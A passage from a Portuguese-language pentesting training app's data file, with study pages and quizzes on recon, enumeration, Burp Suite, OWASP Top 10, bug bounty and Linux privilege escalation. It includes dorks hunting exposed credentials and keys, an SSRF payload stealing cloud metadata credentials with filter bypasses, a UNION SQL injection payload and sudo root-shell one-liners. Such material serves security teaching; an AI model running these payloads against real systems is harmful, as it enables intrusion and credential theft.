      },
      { id: 'web_q7', type: 'quiz',
        question: 'No UNION-based SQLi, por que precisamos saber o número de colunas?',
        options: [
          'Para determinar qual banco de dados está sendo usado',
          'O UNION SELECT precisa ter o mesmo número de colunas da query original para funcionar',
          'Para saber quantos dados podemos extrair por vez',
          'Não precisamos — o UNION funciona com qualquer número'
        ],
        answer: 1,
        explanation: "UNION requer que as queries tenham o mesmo número de colunas. Use ORDER BY para encontrar: ORDER BY 1-- (funciona), ORDER BY 2-- (funciona), ORDER BY 5-- (erro) → 4 colunas. Depois: UNION SELECT 1,2,3,4--"
      }
    ]
  },

  // ══════════════════════════════════════════════
  recon: {
    study: `<div class="study-section">
  <h3 class="study-h3">🔭 Metodologia de Reconhecimento</h3>
  <div class="study-diagram">
    <div class="diag-flow">
      <div class="flow-step green">1. OSINT Passivo<br/><small>Google, Shodan, crt.sh — sem contato</small></div>
      <div class="flow-arrow">↓</div>
      <div class="flow-step cyan">2. DNS Enumeration<br/><small>Subdomínios, MX, TXT, zone transfer</small></div>
      <div class="flow-arrow">↓</div>
      <div class="flow-step purple">3. Technology Stack<br/><small>Wappalyzer, headers, cookies, JS files</small></div>
      <div class="flow-arrow">↓</div>
      <div class="flow-step yellow">4. URL / Endpoint Discovery<br/><small>Wayback, GAU, JS analysis</small></div>
      <div class="flow-arrow">↓</div>
      <div class="flow-step green">5. Mapa de Ataque<br/><small>Superfície completa mapeada</small></div>
    </div>
  </div>

  <h3 class="study-h3">🔍 Google Dorks — Cheat Sheet</h3>
  <div class="code-block"><span class="comment"># Arquivos sensíveis expostos</span>
<span class="flag">site:target.com filetype:env</span>
<span class="flag">site:target.com filetype:sql</span>
<span class="flag">site:target.com filetype:log</span>
<span class="flag">site:target.com ext:php inurl:admin</span>
<span class="flag">site:target.com inurl:backup</span>

<span class="comment"># Painéis de admin expostos</span>
<span class="flag">site:target.com inurl:admin intitle:login</span>
<span class="flag">site:target.com inurl:wp-admin</span>
<span class="flag">site:target.com inurl:phpmyadmin</span>

<span class="comment"># GitHub Dorking (credenciais expostas)</span>
<span class="flag">"target.com" "api_key" site:github.com</span>
<span class="flag">"target.com" "password" site:github.com</span>
<span class="flag">org:empresa filename:.env DB_PASSWORD</span>
<span class="flag">org:empresa "BEGIN RSA PRIVATE KEY"</span>

<span class="comment"># Shodan dorks</span>
<span class="flag">org:"Target Company" port:22</span>
<span class="flag">ssl.cert.subject.CN:target.com</span>
<span class="flag">hostname:target.com http.title:"Dashboard"</span></div>

  <h3 class="study-h3">🌐 Enumeração de Subdomínios</h3>
  <div class="code-block"><span class="comment"># Ferramentas passivas</span>
<span class="cmd">subfinder -d target.com -silent -o subs.txt</span>
<span class="cmd">amass enum -passive -d target.com -o amass.txt</span>
<span class="cmd">curl -s "https://crt.sh/?q=%.target.com&output=json" \</span>
<span class="cmd">  | jq -r '.[].name_value' | sed 's/\*\.//g' | sort -u</span>

<span class="comment"># Verificar hosts ativos</span>
<span class="cmd">cat subs.txt | httpx -silent -status-code -title -o alive.txt</span>

<span class="comment"># URLs históricas</span>
<span class="cmd">gau target.com | grep "\.js$" | sort -u</span>
<span class="cmd">waybackurls target.com | grep "admin\|api\|backup"</span>

<span class="comment"># JS analysis — endpoints escondidos</span>
<span class="cmd">cat jsfiles.txt | getJS | grep "api\|token\|key"</span></div>
</div>`,

    exercises: [
      { id: 'recon_q1', type: 'quiz',
        question: 'Qual é a diferença entre reconhecimento PASSIVO e ATIVO?',
        options: [
          'Passivo usa ferramentas automáticas; ativo é feito manualmente',
          'Passivo coleta informações SEM contato direto com o alvo; ativo faz contato direto (scanning, HTTP requests)',
          'Passivo é mais rápido que ativo sempre',
          'Não há diferença técnica relevante'
        ],
        answer: 1,
        explanation: 'Passivo: OSINT, Google, crt.sh, Shodan — sem alertar o alvo. Ativo: subfinder com resolução DNS, httpx probing, Nmap — contato direto que aparece em logs. Em bug bounty, passivo primeiro para não violar escopo.'
      },
      { id: 'recon_q2', type: 'fill',
        question: 'Qual Google Dork encontra arquivos .env expostos no domínio target.com?',
        answer: 'site:target.com filetype:env',
        explanation: 'filetype:env filtra por extensão. Arquivos .env contêm credenciais: DB_PASSWORD, SECRET_KEY, AWS_ACCESS_KEY. Outros: filetype:sql (dumps de banco), filetype:log (logs de sistema).'
      },
      { id: 'recon_q3', type: 'quiz',
        question: 'O que é Certificate Transparency e como ajuda no bug bounty?',
        options: [
          'É um protocolo de criptografia de certificados SSL',
          'Logs públicos de todos certificados SSL emitidos — revelam subdomínios que a empresa nem queria expor',
          'Ferramenta de varredura de vulnerabilidades SSL/TLS',
          'Sistema de revogação de certificados expirados'
        ],
        answer: 1,
        explanation: 'CT: CAs são obrigadas a registrar todos certificados em logs públicos (RFC 6962). Sites como crt.sh consultam esses logs, revelando TODOS os subdomínios que apareceram em certificados — incluindo internos, staging, dev.'
      },
      { id: 'recon_q4', type: 'quiz',
        question: 'Qual ferramenta coleta emails, nomes, subdomínios e IPs de fontes como Google, Bing e Shodan?',
        options: ['Nmap — network scanner', 'theHarvester — OSINT aggregator', 'Gobuster — directory brute-force', 'Nikto — web scanner'],
        answer: 1,
        explanation: 'theHarvester coleta emails (alvos de phishing), nomes de funcionários, subdomínios, IPs e banners de múltiplas fontes. Comando: theHarvester -d target.com -b all -l 500'
      },
      { id: 'recon_q5', type: 'quiz',
        question: 'O que é "Subdomain Takeover"?',
        options: [
          'Brute force de subdomínios via DNS',
          'Subdomínio aponta para serviço externo desativado — atacante registra o serviço e controla o subdomínio da empresa',
          'DNS cache poisoning em subdomínios',
          'Interceptação de requisições DNS'
        ],
        answer: 1,
        explanation: 'Ex: dev.company.com → CNAME → company.herokuapp.com (desativado). Atacante registra company.herokuapp.com = controla dev.company.com. Pode hospedar phishing, roubar cookies do domínio pai. Paga bem em bug bounty!'
      },
      { id: 'recon_q6', type: 'fill',
        question: 'Qual ferramenta coleta URLs históricas via Wayback Machine e Common Crawl?',
        answer: 'gau',
        explanation: 'gau (Get All URLs) pela Wayback Machine, AlienVault OTX, Common Crawl. Encontra endpoints esquecidos, parâmetros antigos, backup URLs. Alternativa: waybackurls. Pipe: gau target.com | grep "api\\|admin\\|\\.php"'
      },
      { id: 'recon_q7', type: 'quiz',
        question: 'Por que analisar arquivos JavaScript durante recon web?',
        options: [
          'Para encontrar vulnerabilidades de XSS apenas',
          'JS contém endpoints de API hardcoded, chaves de API, URLs internas, tokens e lógica de autenticação',
          'Apenas para saber qual framework front-end foi usado',
          'JS não tem valor em reconhecimento'
        ],
        answer: 1,
        explanation: 'Arquivos JS frequentemente expõem: endpoints de API (/api/v1/internal/users), chaves de API hardcoded, URLs de ambientes (staging, prod), lógica de autorização que pode ser bypassada, segredos de configuração.'
      }
    ]
  }

  // ══════════════════════════════════════════════
  enumeration: {
    study: `<div class="study-section">
  <h3 class="study-h3">⊞ Enumeração — Aprofundando em Cada Serviço</h3>
  <p class="study-p">Após o Nmap, a enumeração aprofunda cada serviço encontrado para maximizar a superfície de ataque.</p>

  <h3 class="study-h3">📂 Web Content Discovery</h3>
  <div class="code-block"><span class="comment"># Gobuster — directory & file brute force</span>
<span class="cmd">gobuster dir -u http://target.com \</span>
<span class="cmd">  -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt \</span>
<span class="cmd">  -x php,html,txt,bak,zip -t 50 -o gobuster.txt</span>

<span class="comment"># ffuf — mais flexível, suporta VHOST</span>
<span class="cmd">ffuf -u http://target.com/FUZZ -w wordlist.txt -mc 200,301,403</span>
<span class="cmd">ffuf -u http://FUZZ.target.com -w subs.txt -fs 0</span>  <span class="comment"># VHOST fuzz</span>

<span class="comment"># Feroxbuster — recursivo automático</span>
<span class="cmd">feroxbuster -u http://target.com -w wordlist.txt --depth 3 -x php</span>

<span class="comment"># Nuclei — templates de vulnerabilidades conhecidas</span>
<span class="cmd">nuclei -u https://target.com -t exposures/ -t cves/ -severity high,critical</span>
<span class="output">[exposures] [.git-config] https://target.com/.git/config</span>
<span class="output">[exposures] [env-file]    https://target.com/.env</span></div>

  <h3 class="study-h3">🖥️ SMB Enumeration</h3>
  <div class="code-block"><span class="comment"># Listar shares sem credenciais (null session)</span>
<span class="cmd">smbclient -L //192.168.1.100 -N</span>
<span class="cmd">crackmapexec smb 192.168.1.100 -u '' -p '' --shares</span>

<span class="comment"># Enumeração completa com enum4linux-ng</span>
<span class="cmd">enum4linux-ng -A 192.168.1.100</span>
<span class="comment"># Mostra: usuários, grupos, shares, políticas de senha</span>

<span class="comment"># Acessar share e listar arquivos</span>
<span class="cmd">smbclient //192.168.1.100/SHARE -N</span>
<span class="cmd">smb: \> ls</span>
<span class="cmd">smb: \> get arquivo_sensivel.txt</span></div>

  <h3 class="study-h3">📧 SMTP User Enumeration</h3>
  <div class="code-block"><span class="comment"># SMTP VRFY — verificar se usuário existe</span>
<span class="cmd">smtp-user-enum -M VRFY -U users.txt -t 192.168.1.100</span>
<span class="output">[+] admin EXISTS</span>
<span class="output">[+] root EXISTS</span>

<span class="comment"># Manual via telnet</span>
<span class="cmd">telnet 192.168.1.100 25</span>
<span class="cmd">VRFY admin</span>
<span class="output">252 2.0.0 admin</span>
<span class="cmd">VRFY naoexiste</span>
<span class="output">550 5.1.1 naoexiste... User unknown</span></div>
</div>`,

    exercises: [
      { id: 'enum_q1', type: 'quiz',
        question: 'Qual flag do Gobuster especifica extensões de arquivo para testar (ex: php, html, txt)?',
        options: ['-t (threads)', '-x (extensions)', '-w (wordlist)', '-e (expanded output)'],
        answer: 1,
        explanation: '-x php,html,txt,bak testa cada palavra da wordlist com essas extensões: /admin → /admin.php, /admin.html, /admin.txt, /admin.bak. Essencial para encontrar arquivos de backup e scripts PHP.'
      },
      { id: 'enum_q2', type: 'fill',
        question: 'Qual ferramenta faz enumeração completa de SMB (usuários, shares, políticas)?',
        answer: 'enum4linux-ng',
        explanation: 'enum4linux-ng -A faz: usuários (-U), shares (-S), grupos (-G), políticas de senha (-P), info do OS (-o). É reescrita moderna do enum4linux em Python3. Alternativa: crackmapexec smb --users --shares.'
      },
      { id: 'enum_q3', type: 'quiz',
        question: 'O que o Nuclei usa como base para detectar vulnerabilidades?',
        options: [
          'Machine learning analisando comportamento',
          'Templates YAML descrevendo requisições e condições de match para cada vulnerabilidade',
          'Análise estática de código fonte',
          'Brute force de parâmetros HTTP'
        ],
        answer: 1,
        explanation: 'Nuclei templates YAML: definem request (método, path, headers, body), matchers (status code, palavras no body, regex) e metadados (CVE, severidade). A comunidade mantém 7000+ templates em nuclei-templates no GitHub.'
      },
      { id: 'enum_q4', type: 'quiz',
        question: 'O que é "null session" no contexto de SMB?',
        options: [
          'Sessão com senha vazia',
          'Conexão SMB sem credenciais (usuário e senha vazios) que pode revelar users/shares em configs antigas',
          'Sessão expirada por timeout',
          'Conexão via IP nulo (0.0.0.0)'
        ],
        answer: 1,
        explanation: 'Null session: conectar ao IPC$ do SMB sem credenciais (-N no smbclient). Sistemas antigos (Windows 2000/XP) retornam lista de usuários, grupos e shares. Ainda funciona em alguns ambientes mal configurados.'
      },
      { id: 'enum_q5', type: 'quiz',
        question: 'Para que serve o ffuf no modo de VHOST fuzzing?',
        options: [
          'Para fazer brute force de senhas via HTTP',
          'Para descobrir virtual hosts do servidor web alterando o header Host nas requisições',
          'Para escanear portas rapidamente',
          'Para testar vulnerabilidades SQL via fuzzing'
        ],
        answer: 1,
        explanation: 'VHOST fuzzing: ffuf -u http://IP -H "Host: FUZZ.target.com" -w subs.txt. Descobre virtual hosts configurados no servidor que não aparecem no DNS público. Pode revelar admin.target.com, dev.target.com, etc.'
      }
    ]
  },

  // ══════════════════════════════════════════════
  burpsuite: {
    study: `<div class="study-section">
  <h3 class="study-h3">🔬 Burp Suite — Arquitetura</h3>
  <div class="cards-grid">
    <div class="info-card"><h4>🔁 PROXY</h4><p>Intercepta e modifica requisições HTTP/S entre browser e servidor. Base de tudo. Porta padrão: 8080.</p></div>
    <div class="info-card"><h4>🔄 REPEATER</h4><p>Replays requisições manualmente com modificações. Ideal para testar payloads um a um e analisar cada resposta detalhadamente.</p></div>
    <div class="info-card"><h4>🎯 INTRUDER</h4><p>Automação de ataques em posições marcadas. Brute force, fuzzing de parâmetros, credential stuffing.</p></div>
    <div class="info-card"><h4>🔍 SCANNER</h4><p>Scan automático de vulnerabilidades (Pro). Detecta SQLi, XSS, SSRF e mais sem intervenção manual.</p></div>
  </div>

  <h3 class="study-h3">⚙️ Configurando o Ambiente</h3>
  <div class="code-block"><span class="comment"># Burp Proxy escuta em 127.0.0.1:8080 por padrão</span>
<span class="comment"># Configurar FoxyProxy no Firefox:</span>
<span class="flag">Proxy: 127.0.0.1  Port: 8080</span>

<span class="comment"># Instalar certificado CA do Burp (para HTTPS)</span>
<span class="flag">1. Acessar http://burpsuite (com proxy ativo)</span>
<span class="flag">2. Clicar "CA Certificate" → baixar cacert.der</span>
<span class="flag">3. Firefox: Preferences → Privacy → View Certificates → Import</span>

<span class="comment"># Definir scope para focar no alvo</span>
<span class="flag">Target → Scope → Add: https://target.com</span>
<span class="flag">Proxy → Options → "Intercept only in-scope"</span></div>

  <h3 class="study-h3">🎯 Intruder — Os 4 Tipos de Ataque</h3>
  <div class="osi-table">
    <div class="osi-row"><span class="osi-name" style="color:var(--green)">Sniper</span><span class="osi-ex">1 wordlist, 1 posição marcada por vez. Ideal para brute force de senha.</span></div>
    <div class="osi-row"><span class="osi-name" style="color:var(--cyan)">Battering Ram</span><span class="osi-ex">1 wordlist, TODAS posições com o mesmo valor simultaneamente.</span></div>
    <div class="osi-row"><span class="osi-name" style="color:var(--yellow)">Pitchfork</span><span class="osi-ex">N wordlists, N posições, iteração paralela linha a linha. Credential stuffing.</span></div>
    <div class="osi-row"><span class="osi-name" style="color:var(--purple)">Cluster Bomb</span><span class="osi-ex">N wordlists, TODAS combinações (produto cartesiano). Brute force user+pass.</span></div>
  </div>

  <h3 class="study-h3">🔧 Extensions Essenciais (BApp Store)</h3>
  <div class="code-block"><span class="flag">Param Miner      → descobre parâmetros hidden via bruteforce</span>
<span class="flag">Autorize         → testa broken access control automaticamente</span>
<span class="flag">Logger++         → log completo de todas as requisições/respostas</span>
<span class="flag">Turbo Intruder   → Intruder em Python — muito mais rápido (race conditions!)</span>
<span class="flag">JWT Editor       → visualizar, editar e forjar tokens JWT facilmente</span>
<span class="flag">Active Scan++    → aprimora o scanner nativo com checks adicionais</span>
<span class="flag">Upload Scanner   → testa bypasses de upload de arquivos</span></div>
</div>`,

    exercises: [
      { id: 'burp_q1', type: 'quiz',
        question: 'Qual ferramenta do Burp é usada para testar payloads individualmente e analisar cada resposta?',
        options: ['Proxy — para interceptar', 'Repeater — para repetir e modificar', 'Intruder — para automação', 'Scanner — detecção automática'],
        answer: 1,
        explanation: 'Repeater: envia a mesma requisição N vezes com variações manuais. Perfeito para testar SQLi, XSS, SSRF, etc. Mostra diff entre respostas. Atalho: Ctrl+R para mandar para o Repeater.'
      },
      { id: 'burp_q2', type: 'quiz',
        question: 'No Intruder, qual tipo de ataque gera TODAS as combinações de duas wordlists?',
        options: ['Sniper', 'Battering Ram', 'Pitchfork', 'Cluster Bomb'],
        answer: 3,
        explanation: 'Cluster Bomb: lista1 × lista2 = todas combinações. 100 users × 1000 senhas = 100.000 requisições. Pitchfork seria 100 (linha 1 user + linha 1 pass, linha 2 user + linha 2 pass...). Cluster Bomb é para quando você não tem pares correlacionados.'
      },
      { id: 'burp_q3', type: 'fill',
        question: 'Qual extensão do Burp testa automaticamente broken access control repetindo requisições com diferentes tokens?',
        answer: 'Autorize',
        explanation: 'Autorize: você navega autenticado como admin, ele automaticamente reenvia cada request com token de usuário normal (ou sem token) e destaca acessos que NÃO deveriam funcionar mas funcionam. Encontra IDOR/BAC automaticamente.'
      },
      { id: 'burp_q4', type: 'quiz',
        question: 'Por que instalar o certificado CA do Burp no browser é necessário?',
        options: [
          'Para acelerar o tráfego HTTP/S',
          'Burp faz MitM no HTTPS — gera certificados dinamicamente assinados por sua CA. Sem instalar a CA, o browser rejeita a conexão',
          'Para habilitar WebSockets no proxy',
          'Necessário apenas para usar o Scanner automático'
        ],
        answer: 1,
        explanation: 'HTTPS = TLS. Burp precisa descriptografar para analisar. Faz MitM: gera cert falso para cada site assinado pela CA do Burp. Sem a CA instalada como confiável no browser → "Certificate not trusted" / ERR_CERT_AUTHORITY_INVALID.'
      },
      { id: 'burp_q5', type: 'quiz',
        question: 'Qual extensão é melhor para explorar Race Conditions via Burp Suite?',
        options: ['Autorize', 'Logger++', 'Turbo Intruder', 'JWT Editor'],
        answer: 2,
        explanation: 'Turbo Intruder (Python-based) envia centenas de requisições em paralelo com timing preciso — essencial para Race Conditions (ex: usar um voucher duas vezes simultaneamente). O Intruder nativo é muito lento para isso.'
      }
    ]
  },

  // ══════════════════════════════════════════════
  owasp: {
    study: `<div class="study-section">
  <h3 class="study-h3">⚠️ OWASP Top 10 — 2021 Edition</h3>
  <p class="study-p">A lista das 10 vulnerabilidades mais críticas em aplicações web. Referência global para pentesters, devs e auditores.</p>

  <div class="owasp-grid">
    <div class="owasp-card"><div class="owasp-num">A01</div><div class="owasp-title">Broken Access Control</div><div class="owasp-desc">IDOR, forced browsing, privilege escalation — #1 em 94% das apps testadas</div></div>
    <div class="owasp-card"><div class="owasp-num">A02</div><div class="owasp-title">Cryptographic Failures</div><div class="owasp-desc">Dados sensíveis em plaintext, hashes fracos (MD5/SHA1), HTTP sem TLS</div></div>
    <div class="owasp-card"><div class="owasp-num">A03</div><div class="owasp-title">Injection</div><div class="owasp-desc">SQLi, Command Injection, XSS, LDAP Injection, NoSQLi</div></div>
    <div class="owasp-card"><div class="owasp-num">A04</div><div class="owasp-title">Insecure Design</div><div class="owasp-desc">Ausência de threat modeling, falhas no design de segurança</div></div>
    <div class="owasp-card"><div class="owasp-num">A05</div><div class="owasp-title">Security Misconfiguration</div><div class="owasp-desc">Default creds, verbose errors, directory listing, debug mode em prod</div></div>
    <div class="owasp-card"><div class="owasp-num">A06</div><div class="owasp-title">Outdated Components</div><div class="owasp-desc">Libs/frameworks desatualizados com CVEs conhecidos</div></div>
    <div class="owasp-card"><div class="owasp-num">A07</div><div class="owasp-title">Auth Failures</div><div class="owasp-desc">Sem rate limiting, session fixation, JWT inseguro, weak passwords</div></div>
    <div class="owasp-card"><div class="owasp-num">A08</div><div class="owasp-title">Integrity Failures</div><div class="owasp-desc">Insecure deserialization, CI/CD pipeline attacks, supply chain</div></div>
    <div class="owasp-card"><div class="owasp-num">A09</div><div class="owasp-title">Logging Failures</div><div class="owasp-desc">Falta de logs de segurança, alertas e monitoramento eficaz</div></div>
    <div class="owasp-card"><div class="owasp-num">A10</div><div class="owasp-title">SSRF</div><div class="owasp-desc">Servidor faz requisições para infraestrutura interna via input do usuário</div></div>
  </div>

  <h3 class="study-h3">🥇 A01 — Broken Access Control em Profundidade</h3>
  <div class="code-block"><span class="comment"># IDOR — Insecure Direct Object Reference</span>
<span class="flag">GET /api/invoice/1001 → sua fatura</span>
<span class="flag">GET /api/invoice/1002 → fatura de OUTRO usuário! (se sem verificação)</span>

<span class="comment"># Forced browsing</span>
<span class="flag">GET /admin/users → acessível sem ser admin</span>
<span class="flag">GET /api/v1/debug/config → expõe configurações</span>

<span class="comment"># Parameter tampering</span>
<span class="flag">POST /updateRole?userId=123&role=admin</span></div>

  <h3 class="study-h3">🌐 A10 — SSRF (Server-Side Request Forgery)</h3>
  <div class="code-block"><span class="comment"># App vulnerável usa URL do usuário para fetch</span>
<span class="flag">POST /fetch-url</span>
<span class="flag">{"url": "http://169.254.169.254/latest/meta-data/iam/security-credentials/"}</span>
<span class="output">{"AccessKeyId":"ASIA...","SecretAccessKey":"...","Token":"..."}</span>

<span class="comment"># Bypass de filtros SSRF</span>
<span class="flag">http://127.0.0.1           → localhost</span>
<span class="flag">http://0.0.0.0             → 0.0.0.0</span>
<span class="flag">http://[::1]               → IPv6 localhost</span>
<span class="flag">http://2130706433          → 127.0.0.1 em decimal</span>
<span class="flag">http://spoofed.burpcollaborator.net → DNS rebinding</span></div>
</div>`,

    exercises: [
      { id: 'owasp_q1', type: 'quiz',
        question: 'Qual vulnerabilidade lidera o OWASP Top 10 2021 (A01)?',
        options: ['SQL Injection', 'Broken Access Control', 'Cryptographic Failures', 'SSRF'],
        answer: 1,
        explanation: 'Broken Access Control subiu para #1 em 2021 (era #5 em 2017). 94% das aplicações testadas apresentaram alguma forma. Inclui: IDOR, missing function level access control, privilege escalation, insecure direct object references.'
      },
      { id: 'owasp_q2', type: 'quiz',
        question: 'O que é um ataque IDOR?',
        options: [
          'Injeção de código JavaScript em formulários web',
          'Acesso a recursos de outros usuários alterando identificadores controláveis na requisição sem verificação de autorização',
          'Interceptação de tokens de sessão via MitM',
          'Brute force de identificadores de sessão'
        ],
        answer: 1,
        explanation: 'IDOR: /api/order/1234 → troca para /api/order/1235 e acessa pedido de outro usuário. A falha está em não verificar se o usuário atual TEM permissão para acessar aquele recurso específico.'
      },
      { id: 'owasp_q3', type: 'fill',
        question: 'Qual IP especial de metadata da AWS pode ser acessado via SSRF para roubar credenciais IAM?',
        answer: '169.254.169.254',
        explanation: '169.254.169.254 é o metadata endpoint do EC2. Via SSRF: /latest/meta-data/iam/security-credentials/ROLE-NAME retorna AccessKeyId, SecretAccessKey e Token temporário. Mesma técnica funciona em GCP (169.254.169.254) e Azure (169.254.169.254).'
      },
      { id: 'owasp_q4', type: 'quiz',
        question: 'JWT com algoritmo "alg: none" — qual é o impacto?',
        options: [
          'Usa criptografia mais forte automaticamente',
          'Permite forjar tokens válidos sem chave: a verificação de assinatura é desabilitada',
          'O servidor rejeita o token por ser inválido',
          'Aumenta performance do servidor de autenticação'
        ],
        answer: 1,
        explanation: 'alg:none: alguns servidores aceitam JWTs sem verificar assinatura quando alg=none. Atacante: decodifica payload, altera (role:admin), remove assinatura, re-codifica com alg:none. Resultado: token de admin forjado sem conhecer a chave secreta.'
      },
      { id: 'owasp_q5', type: 'quiz',
        question: 'Qual das opções é exemplo clássico de Security Misconfiguration (A05)?',
        options: [
          'SQL Injection em campo de busca',
          'Servidor com directory listing habilitado expondo estrutura de arquivos e backups',
          'XSS em campo de comentário',
          'Sessão sem expiração configurada'
        ],
        answer: 1,
        explanation: 'Directory listing: servidor mostra lista de arquivos quando não há index. Outros exemplos A05: credenciais default (admin/admin), stack traces em produção, debug mode ativo, headers de segurança ausentes, contas de serviço com senhas padrão.'
      },
      { id: 'owasp_q6', type: 'quiz',
        question: 'O que protege contra Command Injection (A03)?',
        options: [
          'Usar POST em vez de GET para os parâmetros',
          'Usar HTTPS/TLS na aplicação',
          'Nunca passar input do usuário para funções do SO; usar whitelist e APIs de alto nível sem shell',
          'Implementar rate limiting nas requisições'
        ],
        answer: 2,
        explanation: 'Proteção: NUNCA usar system(), exec(), shell_exec() com input do usuário. Se necessário: whitelist de valores permitidos (apenas IPs válidos, apenas nomes de arquivo predefinidos), escapar input, usar APIs nativas da linguagem.'
      }
    ]
  },

  // ══════════════════════════════════════════════
  bugbounty: {
    study: `<div class="study-section">
  <h3 class="study-h3">💰 Metodologia Bug Bounty</h3>
  <div class="study-diagram">
    <div class="diag-flow">
      <div class="flow-step green">1. Selecionar Programa<br/><small>Ler scope, regras, recompensas</small></div>
      <div class="flow-arrow">↓</div>
      <div class="flow-step cyan">2. Recon Profundo<br/><small>Subdomínios, endpoints, tech stack</small></div>
      <div class="flow-arrow">↓</div>
      <div class="flow-step purple">3. Testar Vulnerabilidades<br/><small>OWASP Top 10 + lógica de negócio</small></div>
      <div class="flow-arrow">↓</div>
      <div class="flow-step yellow">4. Documentar PoC<br/><small>Reproduzir, screenshots, vídeo</small></div>
      <div class="flow-arrow">↓</div>
      <div class="flow-step green">5. Report Profissional<br/><small>Título, CVSS, steps, impacto</small></div>
    </div>
  </div>

  <h3 class="study-h3">📝 Template de Report Profissional</h3>
  <div class="code-block"><span class="comment">## [CRITICAL] SQLi autenticado em /api/search permite dump do banco</span>

<span class="flag">**Severidade:** Critical (CVSS 9.1)</span>
<span class="flag">**Endpoint:** POST https://api.target.com/v2/products/search</span>
<span class="flag">**Auth requerida:** Sim (qualquer usuário)</span>

<span class="flag">### Descrição</span>
<span class="output">O parâmetro "category" não é sanitizado, permitindo SQLi UNION-based.</span>

<span class="flag">### Steps to Reproduce</span>
<span class="output">1. Login: user@test.com / password123</span>
<span class="output">2. POST /api/v2/products/search</span>
<span class="output">3. Body: {"category": "' UNION SELECT 1,user(),3--+-"}</span>
<span class="output">4. Response: {"results":["root@localhost"]}</span>

<span class="flag">### Impacto</span>
<span class="output">- Dump completo do banco (senhas, PII, dados de cartão)</span>
<span class="output">- Potencial RCE via INTO OUTFILE</span>

<span class="flag">### Recomendação</span>
<span class="output">Usar prepared statements. NUNCA concatenar input em queries SQL.</span></div>

  <h3 class="study-h3">🎯 Vulnerabilidades High Value</h3>
  <div class="cards-grid">
    <div class="info-card"><h4>💰 MAIOR PAYOUT</h4><ul>
      <li>SQLi → RCE ($5k–$50k)</li>
      <li>SSRF → metadata cloud ($5k–$20k)</li>
      <li>Auth bypass → account takeover ($3k–$15k)</li>
      <li>XXE out-of-band ($2k–$10k)</li>
      <li>IDOR em dados sensíveis ($1k–$8k)</li>
    </ul></div>
    <div class="info-card"><h4>🔍 MAIS FÁCEIS DE ACHAR</h4><ul>
      <li>IDOR (broken access control)</li>
      <li>Subdomain Takeover</li>
      <li>Exposed .git / .env files</li>
      <li>Default credentials em painéis</li>
      <li>Open Redirect para phishing</li>
    </ul></div>
  </div>
</div>`,

    exercises: [
      { id: 'bb_q1', type: 'quiz',
        question: 'Qual DEVE ser a primeira ação antes de iniciar testes em um programa de bug bounty?',
        options: [
          'Rodar sqlmap no domínio principal imediatamente',
          'Ler cuidadosamente o scope, regras e lista de exclusões do programa',
          'Iniciar scan Nmap em todos os IPs da empresa',
          'Criar múltiplas contas de teste'
        ],
        answer: 1,
        explanation: 'Ler o scope é CRÍTICO e obrigatório. Testar fora do scope = violação das regras = possível ação legal. O scope define: domínios testáveis, funcionalidades excluídas, o que é elegível para bounty e as regras de teste.'
      },
      { id: 'bb_q2', type: 'quiz',
        question: 'Qual é a pontuação CVSS mínima para uma vulnerabilidade ser "Critical"?',
        options: ['7.0', '8.0', '9.0', '9.5'],
        answer: 2,
        explanation: 'CVSS: Informational (0), Low (0.1-3.9), Medium (4.0-6.9), High (7.0-8.9), Critical (9.0-10.0). Programs pagam max em Critical. CVSS 10.0 = impacto total em confidencialidade, integridade E disponibilidade.'
      },
      { id: 'bb_q3', type: 'fill',
        question: 'O que significa receber resposta "Duplicate" em um relatório de bug bounty?',
        answer: 'A vulnerabilidade já foi reportada por outro pesquisador anteriormente',
        explanation: 'Duplicate = outro hunter chegou primeiro. Geralmente sem bounty, às vezes crédito simbólico. Para evitar: foque em funcionalidades novas, alvos recém-adicionados ao programa, vetores não óbvios (lógica de negócio, mobile API, etc.).'
      },
      { id: 'bb_q4', type: 'quiz',
        question: 'O que é "self-XSS" e por que geralmente não é elegível para bounty?',
        options: [
          'XSS que usa a câmera do dispositivo da vítima',
          'XSS que só pode ser explorado pelo próprio usuário no seu browser, sem impactar outros usuários',
          'XSS armazenado que afeta todos os administradores',
          'XSS que requer JavaScript habilitado no browser'
        ],
        answer: 1,
        explanation: 'Self-XSS: executa apenas no browser do próprio atacante (ex: colar código no console JS). Sem impacto em outros usuários = sem risco real de segurança. A maioria dos programas exclui explicitamente do scope.'
      },
      { id: 'bb_q5', type: 'quiz',
        question: 'Qual elemento é OBRIGATÓRIO em um bom relatório de bug bounty?',
        options: [
          'Apenas o link da URL vulnerável',
          'Título descritivo + severidade CVSS + endpoint + steps to reproduce + PoC + impacto',
          'Somente o payload usado para exploração',
          'Lista de outras vulnerabilidades encontradas no mesmo site'
        ],
        answer: 1,
        explanation: 'Relatório completo: título claro descrevendo a vuln, severidade (CVSS), endpoint exato, steps to reproduce passo a passo (reprodutível), Proof of Concept (screenshot/curl/vídeo), impacto no negócio, recomendação de correção.'
      }
    ]
  },

  // ══════════════════════════════════════════════
  privesc: {
    study: `<div class="study-section">
  <h3 class="study-h3">⬆️ Linux PrivEsc — Metodologia Sistemática</h3>
  <div class="study-diagram">
    <div class="diag-flow">
      <div class="flow-step cyan">1. id && whoami && groups<br/><small>Quem sou eu?</small></div>
      <div class="flow-arrow">↓</div>
      <div class="flow-step cyan">2. sudo -l<br/><small>O que posso rodar como root?</small></div>
      <div class="flow-arrow">↓</div>
      <div class="flow-step green">3. find / -perm -4000<br/><small>Binários SUID vulneráveis</small></div>
      <div class="flow-arrow">↓</div>
      <div class="flow-step yellow">4. crontab -l && cat /etc/crontab<br/><small>Jobs periódicos de root</small></div>
      <div class="flow-arrow">↓</div>
      <div class="flow-step purple">5. find / -writable 2>/dev/null<br/><small>Arquivos que posso modificar</small></div>
      <div class="flow-arrow">↓</div>
      <div class="flow-step green">6. uname -a → searchsploit<br/><small>Kernel exploits</small></div>
    </div>
  </div>

  <h3 class="study-h3">🔑 Sudo PrivEsc — GTFOBins na Prática</h3>
  <div class="code-block"><span class="cmd">sudo -l</span>
<span class="output">(root) NOPASSWD: /usr/bin/vim</span>

<span class="comment"># GTFOBins → vim → sudo</span>
<span class="cmd">sudo vim -c ':!/bin/bash'</span>
<span class="output">root@target:~#  ← ROOT!</span>

<span class="comment"># python com sudo</span>
<span class="cmd">sudo python3 -c 'import os; os.system("/bin/bash")'</span>

<span class="comment"># find com sudo</span>
<span class="cmd">sudo find /etc -name passwd -exec /bin/bash \;</span>

<span class="comment"># awk com sudo</span>
<span class="cmd">sudo awk 'BEGIN {system("/bin/bash")}'</span></div>

  <h3 class="study-h3">🕐 Cron Job Exploitation</h3>
